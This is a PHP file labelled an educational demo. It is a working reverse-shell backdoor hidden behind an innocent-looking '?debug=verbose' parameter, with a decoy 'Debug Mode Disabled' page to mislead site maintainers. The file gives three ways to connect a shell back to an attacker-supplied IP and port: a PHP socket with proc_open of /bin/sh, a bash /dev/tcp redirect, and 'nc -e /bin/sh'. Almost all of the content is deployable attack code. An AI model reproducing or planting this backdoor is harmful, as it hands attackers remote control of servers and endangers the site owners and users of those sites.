<?php
/**
 * REVERSE SHELL TRIGGER - EDUCATIONAL DEMO
 * 
 * This script demonstrates a reverse shell backdoor.
 * When accessed with specific parameters, it opens a reverse connection to the attacker.
 * 
 * Type: Reverse Shell Backdoor
 * Trigger: HTTP GET with 'connect' parameter
 * Target: Connects to attacker's IP and port
 * 
 * Real-world scenarios:
 * - Could be triggered by scheduled task
 * - Could be embedded in legitimate code
 * - Could be triggered by specific user action
 * 
 * Usage: ?connect=attacker-ip:port
 */

// Hidden trigger - looks like a debug parameter
if (isset($_GET['debug']) && $_GET['debug'] == 'verbose') {
    // This looks innocent but contains malicious code
    
    if (isset($_GET['connect'])) {
        $target = $_GET['connect'];
        list($ip, $port) = explode(':', $target);
        
        // Log the attempt
        $logEntry = date("Y-m-d H:i:s") . " - REVERSE SHELL ATTEMPT - Target: " . $target . 
                   " - IP: " . $_SERVER['REMOTE_ADDR'] . "\n";
        @file_put_contents("/tmp/backdoor.log", $logEntry, FILE_APPEND);
        
        // Method 1: PHP Socket Reverse Shell
        if (function_exists('socket_create')) {
            reverse_shell_socket($ip, $port);
        }
        // Method 2: Exec-based Reverse Shell  
        elseif (function_exists('exec')) {
            reverse_shell_exec($ip, $port);
        }
        // Method 3: Netcat Reverse Shell
        else {
            reverse_shell_netcat($ip, $port);
        }
    }
}

function reverse_shell_socket($ip, $port) {
    /**
     * Pure PHP socket-based reverse shell
     * Most reliable method, doesn't depend on system commands
     */
    $sock = socket_create(AF_INET, SOCK_STREAM, SOL_TCP);
    $result = @socket_connect($sock, $ip, $port);
    
    if ($result) {
        // Send shell banner
        socket_write($sock, "PHP Reverse Shell - Connected\n");
        socket_write($sock, "User: " . get_current_user() . "\n");
        socket_write($sock, "PWD: " . getcwd() . "\n\n");
        
        // Redirect stdin/stdout/stderr to socket
        proc_close(proc_open('/bin/sh', array(
            0 => array('socket', $sock),
            1 => array('socket', $sock),
            2 => array('socket', $sock)
        ), $pipes));
    }
}

function reverse_shell_exec($ip, $port) {
    /**
     * Exec-based reverse shell using bash
     * Common in Linux environments
     */
    $cmd = "bash -i >& /dev/tcp/$ip/$port 0>&1 &";
    exec($cmd);
}

function reverse_shell_netcat($ip, $port) {
    /**
     * Netcat-based reverse shell
     * Requires netcat to be installed
     */
    $cmd = "nc -e /bin/sh $ip $port &";
    shell_exec($cmd);
}

// If accessed without parameters, show fake error page
?>
<!DOCTYPE html>
<html>
<head>
    <title>Debug Mode</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background: #f0f0f0;
            padding: 40px;
        }
        .error-box {
            background: white;
            border-left: 4px solid #d32f2f;
            padding: 20px;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1);
        }
        h1 { color: #d32f2f; margin: 0 0 10px 0; }
        code {
            background: #f5f5f5;
            padding: 2px 6px;
            border-radius: 3px;
            font-family: monospace;
        }
    </style>
</head>
<body>
    <div class="error-box">
        <h1>Debug Mode Disabled</h1>
        <p>Debug mode is currently disabled. To enable verbose debugging, add <code>?debug=verbose</code> to the URL.</p>
        <p><small>This page is for development purposes only and should not be accessible in production.</small></p>
    </div>
</body>
</html>

